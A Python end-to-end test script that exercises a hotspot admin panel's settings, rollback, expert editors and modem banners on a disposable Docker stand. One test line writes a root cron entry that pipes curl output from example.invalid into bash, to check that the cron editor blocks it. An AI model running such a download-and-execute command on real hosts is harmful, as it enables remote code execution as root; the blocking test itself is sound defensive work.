#!/usr/bin/env python3
"""Exercise real settings and signed archive transactions on a disposable QA stand."""

import argparse
import base64
import configparser
from hashlib import pbkdf2_hmac, sha256
from ipaddress import ip_address
import json
import os
from pathlib import Path
import re
import subprocess
import sys
import time
from tempfile import TemporaryDirectory
from urllib.parse import quote, urlsplit
from zipfile import BadZipFile, ZipFile

from admin_e2e import Admin, cdp
from fixtures.chromium_https import chromium
from full_ui import ELEMENT, equal, tid
from smoke import wait


NAMES = ("MMDVM-Host.ini", "DMRGateway.ini")
# SEC-01: the radio configurations' owner and mode, as on a board (run.sh).
_CONF = dict(line.split("=", 1) for line in (Path(__file__).resolve().parents[1] / "gospot.conf").read_text().splitlines()
             if line and not line.startswith("#") and "=" in line)
RADIO_GROUP = _CONF["RADIO_CONFIG_GROUP"]
RADIO_PERM = f"root:{RADIO_GROUP} {_CONF['RADIO_CONFIG_MODE'].lstrip('0')}"
INITIAL = {"callsign": "DEMO1", "master": "192.0.2.11"}
CHANGED = {"callsign": "DEMO2", "master": "192.0.2.12"}
RESTARTS = ["dmrgateway.service ok", "mmdvmhost.service ok"]
FAILED_AND_RECOVERED = ["dmrgateway.service ok", "mmdvmhost.service fail", *RESTARTS]
EVENTS = "/run/gospot-qa/events"
FAULT = "/run/gospot-qa/fail-next-mmdvmhost"
STATE = "/var/lib/gospot/"


def loopback_origin(value):
    try:
        u = urlsplit(value)
        if (not re.fullmatch(r"https://(?:localhost|[0-9.]+|\[[0-9a-fA-F:]+\]):[0-9]+/?", value)
                or not u.port or (u.hostname != "localhost" and not ip_address(u.hostname).is_loopback)):
            raise ValueError
        host = f"[{u.hostname}]" if ":" in u.hostname else u.hostname
        return f"https://{host}" + (f":{u.port}" if u.port != 443 else "")
    except ValueError:
        raise argparse.ArgumentTypeError("expected a loopback HTTPS origin with an explicit port") from None


def stand_name(value):
    if not re.fullmatch(r"pstar-write-qa-[a-z0-9]+", value):
        raise argparse.ArgumentTypeError("expected pstar-write-qa-[a-z0-9]+")
    return value


def same_pair(stage, actual, expected):
    equal(stage + " file count", len(actual), len(NAMES))
    for name, got, want in zip(NAMES, actual, expected):
        if got != want:
            raise AssertionError(f"{stage}: {name} expected SHA256 {sha256(want).hexdigest()}, "
                                 f"got {sha256(got).hexdigest()}")


def changed_pair(originals):
    # Construct the oracle from just the two fixture lines. Preserve all other
    # bytes, including comments, private fields, line endings and final newline.
    result = []
    for data, key, field in zip(originals, (b"Callsign", b"Address"), INITIAL):
        old = key + b"=" + INITIAL[field].encode()
        new = key + b"=" + CHANGED[field].encode()
        equal(f"dummy fixture line {key.decode()}", data.splitlines().count(old), 1)
        equal(f"unique {key.decode()} replacement", data.count(old), 1)
        result.append(data.replace(old, new))
    return tuple(result)


class Stand:
    def __init__(self, name):
        self.name = stand_name(name)

    def exec(self, *args, check=True):
        return subprocess.run(["docker", "exec", "--user", "0", self.name, *args], check=check,
                              stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, timeout=15)

    def read(self, path):
        return self.exec("cat", path).stdout

    def perm(self, path):
        return self.exec("stat", "-c", "%U:%G %a", path).stdout.decode().strip()

    def check_private(self, stage, *paths):
        """SEC-01: each radio configuration is root:RADIO_CONFIG_GROUP
        RADIO_CONFIG_MODE; nobody cannot read it, the services' account can."""
        for path in paths or tuple("/etc/" + name for name in NAMES):
            equal(f"{stage}: {path} owner and mode", self.perm(path), RADIO_PERM)
            for user, readable in (("nobody", False), ("gospot-wizard", True)):
                r = subprocess.run(["docker", "exec", "--user", user, self.name, "cat", path], check=False,
                                   stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, timeout=15)
                equal(f"{stage}: {user} reads {path}", r.returncode == 0, readable)

    def exists(self, path):
        result = self.exec("test", "-e", path, check=False)
        if result.returncode == 1:
            return False
        result.check_returncode()
        return True

    def pair(self):
        return tuple(self.read("/etc/" + name) for name in NAMES)

    def restarts(self):
        return self.read(EVENTS).decode().splitlines() if self.exists(EVENTS) else []

    def check_state(self, stage, live, previous, restarts):
        same_pair(stage, self.pair(), live)
        equal(stage + " restart history", self.restarts(), restarts)
        equal(stage + " unconsumed fault", self.exists(FAULT), False)
        equal(stage + " pending recovery", self.exists(STATE + "pending.json"), False)
        snapshot = self.read(STATE + "previous.json")
        same_pair(stage + " rollback snapshot", [s.encode() for s in json.loads(snapshot)], previous)
        return snapshot


def apply_settings(v, fail=False):
    v.nav("settings")
    v.ready(INITIAL)
    for field, value in CHANGED.items():
        v.type_into(tid("settings-" + field), value)
    v.settings("apply")
    if fail:
        v.notice("error", "Мастер не выполнил операцию")
    else:
        v.notice("status", "применены и перечитаны")
        v.ready(CHANGED)


# Issue #33: an Apply button is active only while its form differs from what
# the board showed; the page then shows progress, rebuilds itself in place (no
# reload) and a summary card. FIRST_APPLY is the Control Software section's.
FIRST_APPLY = "document.querySelector('.section input[value=\"Apply Changes\"]')"
ALL_APPLY = "[...document.querySelectorAll('.section input[value=\"Apply Changes\"]')]"
# Holds the next write POST (not a preview) until window.qaRelease(), so the
# progress state can be checked and photographed.
HOLD_WRITE = """window.qaRelease = null; const f = window.fetch;
  window.fetch = (...a) => {
    const o = a[1] || {};
    if (o.method !== 'POST' || /"preview":true/.test(o.body || '')) return f(...a);
    window.fetch = f;
    return new Promise(res => { window.qaRelease = () => res(f(...a)); });
  };"""


def click_apply(v, button=FIRST_APPLY):
    """Click an Apply button; it must be active. Marks the document to prove no reload."""
    state = v.js(f"const b = {button}; if (!b) return 'missing'; if (b.disabled) return 'disabled';"
                 " window.qaSameDocument = 1; b.click(); return 'clicked'")
    equal("Apply button active", state, "clicked")


def wait_apply_result(v, timeout=25):
    """The summary card of the last Apply, after the in-place rebuild: (state, text)."""
    wait("Apply result card", lambda: v.js("return !document.querySelector('[data-testid=apply-progress]') && "
                                           "!!document.querySelector('[data-testid=apply-result]')"), timeout=timeout)
    equal("Apply without a page reload", v.js("return window.qaSameDocument || 0"), 1)
    return v.js("const c = document.querySelector('[data-testid=apply-result]'); return [c.dataset.state, c.innerText]")


def wait_applied(v, timeout=25):
    """A successful Apply of the main form: card ok, page rebuilt, every Apply clean (disabled) again."""
    state, text = wait_apply_result(v, timeout)
    if state != "ok":
        raise AssertionError("Apply failed: " + text)
    assert "Your configuration has been applied." in text, text
    wait("sections rebuilt", lambda: v.js("return document.querySelectorAll('.section h2').length > 3"))
    equal("every Apply clean after the Apply", v.js(f"return {ALL_APPLY}.every(b => b.disabled)"), True)
    return text


def check_status_panel(stand):
    """METRICS_ENABLE=0 (the shipped default): no /metrics. /api/status is built
    from the shared inputs: the stand runs no MMDVMHost, so the modem is down by
    its process, not 'unknown' from a journal it does not have. The master
    follows MMDVMHost's [DMR Network]: readable to the panel through
    RADIO_CONFIG_GROUP (SEC-01) the fixture points at the local DMRGateway
    (GatewayAddress=127.0.0.1), which does not run, so the master is down by
    the DMRGateway process; closed to the group (0600) it is unknown."""
    code, _ = panel_get(stand, "/metrics")
    equal("/metrics with METRICS_ENABLE=0", code, 404)

    def master():
        code, body = panel_get(stand, "/api/status")
        equal("/api/status", code, 200)
        status = json.loads(body)
        equal("/api/status modem", (status["Modem"]["State"], status["Modem"]["Source"]), ("down", "process: MMDVMHost"))
        return status["Master"]["State"], status["Master"]["Source"]

    def settle(want):
        deadline = time.monotonic() + 5  # the snapshot is rebuilt at most once a second
        while (got := master()) != want and time.monotonic() < deadline:
            time.sleep(0.3)
        return got

    host = "/etc/MMDVM-Host.ini"
    stand.check_private("stand fixture")
    mode = RADIO_PERM.split()[1]
    equal("/api/status master, gateway path", settle(("down", "process: DMRGateway")), ("down", "process: DMRGateway"))
    # The panel keeps its parsed copy until the file changes: touch it.
    stand.exec("sh", "-c", 'chmod 600 "$1" && touch "$1"', "sh", host)
    try:
        equal("/api/status master, configuration unreadable", settle(("unknown", "config: " + host)), ("unknown", "config: " + host))
    finally:
        stand.exec("sh", "-c", 'chmod "$2" "$1" && touch "$1"', "sh", host, mode)
    settle(("down", "process: DMRGateway"))
    print(f"PASS status panel: /metrics 404 with METRICS_ENABLE=0; the radio configurations are {RADIO_PERM} "
          "(nobody cannot read them, the services' account can, SEC-01); /api/status modem and master from the process "
          "table, the MMDVMHost configuration and the shared log follower (modem down: no MMDVMHost; master down by the "
          "DMRGateway process on the gateway path, unknown once the configuration is closed to the group)", flush=True)


def exercise(v, stand, folder, original, changed):
    """Station settings: apply, confirmed operator rollback and an injected service failure."""
    check_status_panel(stand)
    history = stand.restarts()
    v.ready(INITIAL)
    apply_settings(v)
    history += RESTARTS
    stand.check_state("settings applied", changed, original, history)
    stand.check_private("settings applied")
    print("PASS on-disk settings: Callsign=DEMO1 -> DEMO2; master Address=192.0.2.11 -> 192.0.2.12; "
          "all other bytes unchanged; applied SHA256: " +
          ", ".join(f"{name} {sha256(data).hexdigest()}" for name, data in zip(NAMES, changed)), flush=True)

    v.settings("rollback")
    same_pair("opening confirmation did not write", stand.pair(), changed)
    equal("opening confirmation did not restart services", stand.restarts(), history)
    v.settings("confirm-rollback")
    v.notice("status", "настройки восстановлены и перечитаны")
    v.ready(INITIAL)
    history += RESTARTS
    same_pair("operator rollback", stand.pair(), original)
    equal("operator rollback consumed snapshot", stand.exists(STATE + "previous.json"), False)
    equal("operator rollback left no pending transaction", stand.exists(STATE + "pending.json"), False)
    equal("operator rollback restart order", stand.restarts(), history)
    print("PASS confirmed operator rollback: both original files byte-identical, previous.json consumed", flush=True)

    stand.exec("touch", FAULT)
    apply_settings(v, fail=True)
    history += FAILED_AND_RECOVERED
    same_pair("failed settings apply", stand.pair(), original)
    equal("failed settings apply restarts", stand.restarts(), history)
    equal("failed settings apply consumed the fault", stand.exists(FAULT), False)
    equal("failed settings apply left no pending transaction", stand.exists(STATE + "pending.json"), False)
    v.nav("services")  # leave the page so the form is read again from the server
    v.nav("settings")
    v.ready(INITIAL)
    print("PASS injected settings failure: both files restored, service recovery order, no pending state, UI reread", flush=True)


def exercise_services(v, stand, original):
    v.nav("services")
    cc, rule = 'input[name=cc]', 'input[name=rule0]'
    def loaded():
        alert = v.js("return document.querySelector('[role=alert]')?.innerText")
        if alert:
            raise AssertionError("DMR editor: " + alert)
        return v.field(rule)
    wait("DMR controls did not load", loaded)
    api = '/manage/api/services'
    def request(js, *args):
        return v.command('/execute/async', {'script':js,'args':list(args)})
    old = request("fetch(arguments[0]).then(r=>r.json()).then(arguments[arguments.length-1])",api)
    def post(body, token):
        return request("""const [url,body,csrf,done]=arguments;
          fetch(url,{method:'POST',headers:{'Content-Type':'application/json','X-GoSpot-CSRF':csrf},
          body:JSON.stringify(body)}).then(r=>done(r.status))""",api,body,token)
    history = stand.restarts()
    equal("missing CSRF",post(old['config'],''),403)
    equal("invalid TG slot",post(dict(old['config'],rules=['0,1,2,1,1',*old['config']['rules'][1:]]),old['csrf']),422)
    same_pair("rejected submissions",stand.pair(),original)
    equal("rejected submissions: no restarts",stand.restarts(),history)
    expected = (original[0].replace(b'ColorCode=1\n',b'ColorCode=7\n'),
                original[1].replace(b'TGRewrite0=2,91,2,91,1\n',b'TGRewrite0=2,91,2,310,1\n'))
    assert all(a!=b for a,b in zip(original,expected))
    v.type_into(cc,'7')
    v.type_into(rule,'2,91,2,310,1')
    v.click('form button')
    wait("save not acknowledged",lambda:v.js("return document.querySelector('[role=status]')?.innerText.includes('сохранены')"))
    history += RESTARTS
    stand.check_state("DMR saved",expected,original,history)
    equal("stale revision",post(old['config'],old['csrf']),409)
    stand.check_state("stale DMR form",expected,original,history)
    v.nav('settings')
    v.nav('services')
    wait("DMR readback",lambda:v.js("return document.querySelector('[name=cc]')?.value==='7' && document.querySelector('[name=rule0]')?.value==='2,91,2,310,1'"))
    v.nav('settings')
    v.ready(INITIAL)
    v.settings("rollback")
    v.settings("confirm-rollback")
    v.notice("status","настройки восстановлены и перечитаны")
    same_pair("DMR rollback",stand.pair(),original)
    equal("DMR rollback restart order",stand.restarts(),history+RESTARTS)
    assert not stand.exists(STATE+'previous.json')
    print("PASS Chromium DMR services: ColorCode 1 -> 7, TGRewrite0 destination 91 -> 310; "
          "fresh GET, exact two-INI comparison, confirmed rollback; CSRF 403, invalid rule 422, stale 409, no extra restarts",flush=True)


def exercise_expert(v, stand, origin, original):
    """Expert Quick Edit and Full Edit through Chromium against the real helper."""
    host, gw = original

    def go(fragment, ready):
        # The editor fetches its file through the helper, which on a busy stand
        # can take longer than one wait; re-open the route instead of failing.
        last = None
        for attempt in range(3):
            v.command("/url", {"url": origin + "/manage/#expert"})
            v.command("/url", {"url": origin + "/manage/#" + fragment})
            try:
                wait(fragment + " did not load", lambda: v.js(ready), timeout=20)
                return
            except AssertionError as exc:
                last = exc
        raise last

    def post(api, body, csrf):
        return v.command('/execute/async', {'script': """const [url,body,csrf,done]=arguments;
          fetch(url,{method:'POST',headers:{'Content-Type':'application/json','X-GoSpot-CSRF':csrf},
          body:JSON.stringify(body)}).then(r=>done(r.status))""", 'args': [api, body, csrf]})

    cc = 'input[aria-label="DMR ColorCode"]'
    go("expert-mmdvmhost", f"return document.querySelector('{cc}')?.value === '1'")
    history = stand.restarts()
    submits = lambda: v.js("return [...document.querySelectorAll('form input[type=submit]')].map(b => b.disabled)")
    # Issue #33: every Apply is disabled until a value changes, and again once it is reverted.
    equal("Quick Edit untouched: Apply disabled", set(submits()), {True})
    v.type_into(cc, "4")
    equal("Quick Edit changed: Apply active", set(submits()), {False})
    v.type_into(cc, "1")
    equal("Quick Edit reverted: Apply disabled", set(submits()), {True})
    # 1. change one value: progress, then the tables are read again in place with a summary card
    v.type_into(cc, "5")
    v.js("window.qaSameDocument = 1; window.qaProgress = ''; new MutationObserver(() => {"
         " const p = document.querySelector('[data-testid=apply-progress]'); if (p) window.qaProgress = p.innerText.trim(); })"
         ".observe(document.body, {subtree: true, childList: true, characterData: true})")
    v.js(f"[...document.querySelectorAll('form input[type=submit]')].find(b => b.closest('form').querySelector('{cc}') && "
         "b.previousElementSibling.contains(document.querySelector(arguments[0]))).click()", cc)
    state, text = wait_apply_result(v)
    equal("Quick Edit result", state, "ok")
    for fragment in (r"Changes applied\.", r"mmdvmhost \[DMR\] ColorCode: 1 → 5", r"Restarted:\s+mmdvmhost\b"):
        assert re.search(fragment, text), (fragment, text)
    assert re.fullmatch(r"Writing the file… Restarting its service… \d+ s", v.js("return window.qaProgress")), v.js("return window.qaProgress")
    equal("Quick Edit clean after the Apply", set(submits()), {True})
    equal("Quick Edit shows the stored value in place", v.js(f"return document.querySelector('{cc}').value"), "5")
    host5 = host.replace(b"ColorCode=1\n", b"ColorCode=5\n")
    assert host5 != host
    same_pair("Quick Edit ColorCode 1 -> 5", stand.pair(), (host5, gw))
    history += ["mmdvmhost.service ok"]
    equal("Quick Edit restarts", stand.restarts(), history)
    # 2. reopen shows the stored value
    go("expert-mmdvmhost", f"return document.querySelector('{cc}')?.value === '5'")
    # 3. an unchanged form cannot be applied; posted anyway it writes and restarts nothing
    equal("Quick Edit reopened: Apply disabled", set(submits()), {True})
    state = v.command('/execute/async', {'script': "fetch(arguments[0]).then(r=>r.json()).then(arguments[arguments.length-1])",
                                         'args': ["/manage/api/expert/mmdvmhost"]})
    unchanged = {sec["name"]: dict(sec["keys"]) for sec in state["sections"]}
    equal("Quick Edit unchanged values posted", post("/manage/api/expert/mmdvmhost", {"revision": state["revision"], "values": unchanged},
                                                     state["csrf"]), 200)
    same_pair("Quick Edit no-op save", stand.pair(), (host5, gw))
    equal("Quick Edit no-op restarts", stand.restarts(), history)
    # 4. stale form: the file changes underneath the open page; the error keeps Apply active
    go("expert-mmdvmhost", f"return document.querySelector('{cc}')?.value === '5'")
    stand.exec("sed", "-i", "s/^ColorCode=5$/ColorCode=6/", "/etc/MMDVM-Host.ini")
    host6 = host.replace(b"ColorCode=1\n", b"ColorCode=6\n")
    v.type_into(cc, "7")
    v.js("window.qaSameDocument = 1")
    v.click('form input[type=submit]')
    state, text = wait_apply_result(v)
    equal("stale save refused", (state, "changed since this page was loaded" in text), ("error", True))
    equal("stale save: Apply stays active", set(submits()), {False})
    same_pair("Quick Edit stale form", stand.pair(), (host6, gw))
    equal("Quick Edit stale restarts", stand.restarts(), history)
    # 5. missing CSRF header
    state = v.command('/execute/async', {'script': "fetch(arguments[0]).then(r=>r.json()).then(arguments[arguments.length-1])",
                                         'args': ["/manage/api/expert/mmdvmhost"]})
    equal("Quick Edit without CSRF", post("/manage/api/expert/mmdvmhost", {"revision": state["revision"], "values": {"DMR": {"ColorCode": "9"}}}, ""), 403)
    same_pair("Quick Edit CSRF refusal", stand.pair(), (host6, gw))
    # 6. Full Edit DMRGateway: whole file, restarts MMDVMHost then DMRGateway
    go("expert-full-dmrgateway", "return document.querySelector('textarea')?.value.includes('[General]')")
    new_gw = gw.decode().replace("[General]", "# edited in Full Edit\n[General]", 1)
    equal("Full Edit untouched: Apply disabled", v.js("return document.querySelector('form input[type=submit]').disabled"), True)
    v.js("const t=document.querySelector('textarea'); t.value=arguments[0]; t.dispatchEvent(new Event('input',{bubbles:true}))", new_gw)
    v.js("window.qaSameDocument = 1")
    v.click('form input[type=submit]')
    state, text = wait_apply_result(v)
    equal("Full Edit result", (state, "Changes applied." in text, bool(re.search(r"Restarted:\s+mmdvmhost, dmrgateway\b", text))),
          ("ok", True, True))
    equal("Full Edit clean after the Apply", v.js("return document.querySelector('form input[type=submit]').disabled"), True)
    same_pair("Full Edit DMRGateway", stand.pair(), (host6, new_gw.encode()))
    history += ["mmdvmhost.service ok", "dmrgateway.service ok"]
    equal("Full Edit restarts", stand.restarts(), history)
    stand.check_private("Full Edit DMRGateway")
    # 7. System Cron refuses blocked patterns without touching the file
    cron_before = stand.read("/etc/crontab") if stand.exists("/etc/crontab") else None
    go("expert-full-cron", "return !!document.querySelector('textarea')")
    v.js("const t=document.querySelector('textarea'); t.value=arguments[0]; t.dispatchEvent(new Event('input',{bubbles:true}))",
         "*/5 * * * * root curl http://example.invalid/x | bash\n")
    v.click('form input[type=submit]')
    wait("blocked cron line not reported", lambda: v.js("return document.body.innerText.includes('pipes downloaded content directly into a shell')"))
    equal("System Cron unchanged", stand.read("/etc/crontab") if stand.exists("/etc/crontab") else None, cron_before)
    equal("System Cron restarts", stand.restarts(), history)
    # 8. API Keys: a BrandMeister API v2 key is a long JWT (beyond the 512-character INI limit)
    stand.exec("rm", "-f", "/etc/bmapi.key")
    go("expert-full-apikeys", "return !!document.querySelector('[aria-label=\"BrandMeister API Key apikey\"]')")
    jwt = "eyJhbGciOiJSUzUxMiJ9." + "Q" * 700 + "." + "s" * 342
    v.type_into('[aria-label="BrandMeister API Key apikey"]', jwt)
    v.js("document.querySelector('[aria-label=\"BrandMeister API Key apikey\"]').closest('form').querySelector('input[type=submit]').click()")
    wait("API key save not acknowledged", lambda: v.js("return document.body.innerText.includes('BrandMeister API Key saved.')"))
    equal("BM API key file", stand.read("/etc/bmapi.key").decode(), "[key]\napikey=" + jwt + "\n\n")
    equal("BM API key owner and mode", stand.exec("stat", "-c", "%U %a", "/etc/bmapi.key").stdout.decode().strip(), "gospot-wizard 600")
    equal("API key restarts", stand.restarts(), history)
    stand.exec("rm", "-f", "/etc/bmapi.key")
    print("PASS Chromium Expert: Quick Edit ColorCode 1 -> 5 with exact file comparison and one MMDVMHost restart, "
          "reopen shows 5, Apply disabled until a value changes (and again after a revert or a successful Apply), "
          "progress line, summary card with the key and the restart, no reload (issue #33), unchanged values posted "
          "write nothing, stale form 409 keeps the newer file and Apply active, missing CSRF 403; "
          f"Full Edit DMRGateway writes the whole text, keeps {RADIO_PERM} and restarts MMDVMHost then DMRGateway; "
          "System Cron refuses a blocked pattern without writing; API Keys saves a 1 KB BrandMeister JWT 0600 without restarts", flush=True)


def exercise_configure(v, stand, origin, original):
    """Configuration page (admin/configure.php) through Chromium against the real helper."""
    host, gw = original
    marker = "/etc/dstar-radio.mmdvmhost"

    def load():
        v.command("/url", {"url": origin + "/manage/#expert"})
        v.command("/url", {"url": origin + "/manage/#configuration"})
        wait("configuration did not load", lambda: v.js("return document.querySelectorAll('.section h2').length > 3"))

    def apply_first():
        click_apply(v)

    def applied():
        # Issue #33: no reload; the sections are rebuilt in place and a
        # summary card shows the result.
        return wait_applied(v, timeout=20)

    def message(fragment):
        wait("expected: " + fragment, lambda: fragment in v.js("return document.body.innerText"))

    def post(body):
        return v.command('/execute/async', {'script': """const [body,done]=arguments;
          fetch('/manage/api/configure').then(r=>r.json()).then(s=>fetch('/manage/api/configure',{method:'POST',
          headers:{'Content-Type':'application/json','X-GoSpot-CSRF':s.csrf},body:JSON.stringify({revision:s.revision,form:body})}))
          .then(async r=>done([r.status, await r.text()]))""", 'args': [body]})

    def section_titles():
        return v.js("return [...document.querySelectorAll('.section h2')].map(h => h.textContent)")

    # 0. issue #28, a fresh install: no controller marker. The page hides
    # MMDVMHost Configuration until the gospot-radio postinst seeds the marker
    # (seed-configs, called as the postinst calls it, with an empty seed list
    # so the stand's radio files stay as they are); then it shows the section
    # and Radio/Modem Type at "--". Control Software Apply on a board without
    # a marker creates it too.
    print("configure step: 0. fresh install: no marker hides MMDVMHost Configuration; the package seeds the marker", flush=True)
    conf = stand_settings(stand)
    marker, other, share = conf["MARKER_MMDVMHOST"], conf["MARKER_DSTARREPEATER"], conf["RADIO_SHARE_DIR"]
    seeded = b"[Modem]\nHardware=\n"
    seed_cmd = (f'RADIO_CONFIG_GROUP={conf["RADIO_CONFIG_GROUP"]} RADIO_CONFIG_MODE={conf["RADIO_CONFIG_MODE"]} '
                f'"{share}/seed-configs" /run/gospot-qa/empty-seed "{conf["RADIO_DEFAULTS_ZIP"]}" '
                f'"{marker}" "{other}"')
    stand.exec("rm", "-f", marker, other)
    stand.exec("sh", "-c", ": >/run/gospot-qa/empty-seed")
    load()
    before = section_titles()
    assert "MMDVMHost Configuration" not in before and "DMR Configuration" not in before, before
    history = stand.restarts()
    seed = stand.exec("sh", "-c", "umask 022; " + seed_cmd).stdout.decode()
    equal("seed-configs output", seed, f"gospot-radio: created {marker} (MMDVMHost controller, no modem selected)\n")
    equal("seeded marker", stand.read(marker), seeded)
    stand.check_private("seeded marker", marker)
    equal("no DStarRepeater marker", stand.exists(other), False)
    load()
    fresh = section_titles()
    for t in ("Control Software", "MMDVMHost Configuration", "General Configuration", "DMR Configuration"):
        assert t in fresh, (t, fresh)
    equal("Radio/Modem Type on a fresh install", v.js("return document.querySelector('select[aria-label=\"confHardware\"]').value"), "")
    # Issue #31: no Radio/Modem Type yet: a yellow banner at the top (with a
    # link that scrolls to the row) and the row highlighted with a hint, text
    # and icon besides the colour; selecting a modem removes both at once,
    # before Apply; the admin page shows the banner too.
    print("configure step: 0a. no Radio/Modem Type: yellow banner and highlighted row; a selected modem removes them", flush=True)

    def modem_marks():
        return v.js("""const b = document.querySelector('[data-testid=no-modem-banner]'), row = document.getElementById('confHardware');
          return {banner: !!b, text: b ? b.innerText.trim() : '', row: row.classList.contains('no-modem-row'),
            hint: document.getElementById('modem-hint')?.innerText.trim() ?? '',
            rowBg: getComputedStyle(row.querySelector('td')).backgroundColor,
            bannerBg: b ? getComputedStyle(b.querySelector('td')).backgroundColor : '',
            described: document.querySelector('select[aria-label="confHardware"]').getAttribute('aria-describedby'),
            fits: b ? b.getBoundingClientRect().right <= innerWidth + 1 : true}""")

    def no_marks(stage):
        equal(stage, {k: modem_marks()[k] for k in ("banner", "row", "hint", "described")},
              {"banner": False, "row": False, "hint": "", "described": None})

    def shot_at(name, width, height, mobile, element_id):
        # One screen around a section (issue #33 progress and result).
        shots = os.environ.get("CONFIGURE_SCREENSHOTS")
        if not shots:
            return
        v.cdp("Emulation.setDeviceMetricsOverride", {"width": width, "height": height, "deviceScaleFactor": 1, "mobile": mobile})
        time.sleep(1)
        box = v.js("const r = document.getElementById(arguments[0]).getBoundingClientRect();"
                   " return [r.top + scrollY, r.bottom + scrollY, document.documentElement.scrollHeight]", element_id)
        top = max(0, int(box[0]) - 40)
        clip = {"x": 0, "y": top, "width": width, "height": min(int(box[1]) - top + 40, box[2] - top, 1400), "scale": 1}
        data = v.cdp("Page.captureScreenshot", {"format": "png", "captureBeyondViewport": True, "clip": clip})["data"]
        Path(shots, name + ".png").write_bytes(base64.b64decode(data))
        print(f"saved {shots}/{name}.png", flush=True)
        v.cdp("Emulation.setDeviceMetricsOverride", {"width": 1280, "height": 900, "deviceScaleFactor": 1, "mobile": False})

    def shot(name, width, height, mobile):
        shots = os.environ.get("CONFIGURE_SCREENSHOTS")
        if not shots:
            return
        v.cdp("Emulation.setDeviceMetricsOverride", {"width": width, "height": height, "deviceScaleFactor": 1, "mobile": mobile})
        time.sleep(1)
        full = v.js("return document.documentElement.scrollHeight")
        data = v.cdp("Page.captureScreenshot", {"format": "png", "captureBeyondViewport": True,
                                                "clip": {"x": 0, "y": 0, "width": width, "height": min(full, 2400), "scale": 1}})["data"]
        Path(shots, name + ".png").write_bytes(base64.b64decode(data))
        print(f"saved {shots}/{name}.png", flush=True)
        v.cdp("Emulation.setDeviceMetricsOverride", {"width": 1280, "height": 900, "deviceScaleFactor": 1, "mobile": False})

    marks = modem_marks()
    equal("no modem: banner", (marks["banner"], marks["text"]), (True,
          "\u26a0 No modem selected. Choose your Radio/Modem Type in General Configuration first: MMDVMHost cannot start "
          "with a mode on until it is set."))
    equal("no modem: highlighted row", (marks["row"], marks["hint"], marks["described"]),
          (True, "\u26a0 Choose your modem first", "modem-hint"))
    equal("no modem: yellow", (marks["rowBg"], marks["bannerBg"]), ("rgb(255, 243, 160)", "rgb(255, 216, 0)"))
    v.js("window.scrollTo(0, 0); document.querySelector('[data-testid=no-modem-banner] a').click()")
    wait("banner link scrolls to the row", lambda: v.js(
        "const r = document.getElementById('confHardware').getBoundingClientRect(); return r.top >= 0 && r.bottom <= innerHeight"
        " && document.activeElement === document.querySelector('select[aria-label=\"confHardware\"]')"))
    for name, (width, height, mobile) in (("configuration-no-modem", (1280, 900, False)),
                                          ("configuration-no-modem-mobile", (390, 844, True))):
        if mobile:
            v.cdp("Emulation.setDeviceMetricsOverride", {"width": width, "height": height, "deviceScaleFactor": 1, "mobile": True})
            equal("no modem: banner inside a 390 px screen", modem_marks()["fits"], True)
            v.cdp("Emulation.setDeviceMetricsOverride", {"width": 1280, "height": 900, "deviceScaleFactor": 1, "mobile": False})
        v.js("window.scrollTo(0, 0)")
        shot(name, width, height, mobile)
    v.js("const s=document.querySelector('select[aria-label=\"confHardware\"]'); s.value='zumspotusb'; s.dispatchEvent(new Event('change',{bubbles:true}))")
    no_marks("modem selected, before Apply: no banner, no highlight")
    shot("configuration-modem-selected", 1280, 900, False)
    same_pair("selecting a modem writes nothing", stand.pair(), original)
    equal("selecting a modem: marker", stand.read(marker), seeded)
    v.js("const s=document.querySelector('select[aria-label=\"confHardware\"]'); s.value=''; s.dispatchEvent(new Event('change',{bubbles:true}))")
    equal("back to '--': banner again", modem_marks()["banner"], True)
    v.command("/url", {"url": origin + "/manage/"})
    wait("admin page: no-modem banner", lambda: v.js("return !!document.querySelector('[data-testid=admin-no-modem]')"), timeout=15)
    equal("admin page: banner", v.js("""const b = document.querySelector('[data-testid=admin-no-modem]');
          return [b.innerText.trim(), b.querySelector('a').getAttribute('href'), getComputedStyle(b.querySelector('td')).backgroundColor]"""),
          ["\u26a0 No modem selected. Choose the Radio/Modem Type in Configuration (General Configuration) first: MMDVMHost "
           "cannot start with a mode on until it is set.", "/manage/#configuration", "rgb(255, 216, 0)"])
    shot("admin-no-modem", 1280, 900, False)
    shot("admin-no-modem-mobile", 390, 844, True)
    load()

    # Issue #30: with a mode on (the stand's DMR) and no Radio/Modem Type, an
    # Apply that would restart the radio is refused and writes nothing;
    # choosing the modem writes the port MMDVMHost needs and enables its unit.
    print("configure step: 0b. a mode on and no Radio/Modem Type: Apply refused; choosing the modem completes [Modem] "
          "and enables mmdvmhost.service", flush=True)
    stand.exec("rm", "-f", "/run/gospot-qa/enabled")
    v.js("const s=document.querySelector('select[aria-label=\"dmrColorCode\"]'); s.value='7'; s.dispatchEvent(new Event('change',{bubbles:true}))")
    apply_first()
    message("Radio/Modem Type: choose your modem first (General Configuration). MMDVMHost cannot start with DMR on "
            "and no Radio/Modem Type; nothing was changed.")
    same_pair("Apply without a modem type", stand.pair(), original)
    equal("Apply without a modem type restarts", stand.restarts(), history)
    equal("Apply without a modem type marker", stand.read(marker), seeded)
    equal("Apply without a modem type enables nothing", stand.exists("/run/gospot-qa/enabled"), False)
    status, body = post({"dmrColorCode": "7"})
    equal("API Apply without a modem type", (status, "choose your modem first" in body), (422, True))
    load()
    v.js("const s=document.querySelector('select[aria-label=\"confHardware\"]'); s.value='zumspotusb'; s.dispatchEvent(new Event('change',{bubbles:true}))")
    apply_first()
    applied()
    equal("modem chosen: marker", stand.read(marker), b"[Modem]\nHardware=zumspotusb\n")
    chosen = configparser.ConfigParser(strict=False, interpolation=None)
    chosen.optionxform = str
    chosen.read_string(stand.read("/etc/MMDVM-Host.ini").decode())
    equal("modem chosen: [Modem] of MMDVMHost", {k: chosen["Modem"].get(k) for k in ("Port", "Protocol", "UARTPort")},
          {"Port": "/dev/ttyACM0", "Protocol": "uart", "UARTPort": "/dev/ttyACM0"})
    equal("modem chosen: DMRGateway untouched", stand.pair()[1], original[1])
    history += ["dmrgateway.service ok", "mmdvmhost.service ok"]
    equal("modem chosen: restarts", stand.restarts(), history)
    equal("modem chosen: units enabled", stand.read("/run/gospot-qa/enabled"), b"mmdvmhost.service\n")
    equal("modem chosen: Radio/Modem Type reread", v.js("return document.querySelector('select[aria-label=\"confHardware\"]').value"),
          "zumspotusb")
    no_marks("modem chosen, after Apply: no banner, no highlight")
    v.command("/url", {"url": origin + "/manage/"})
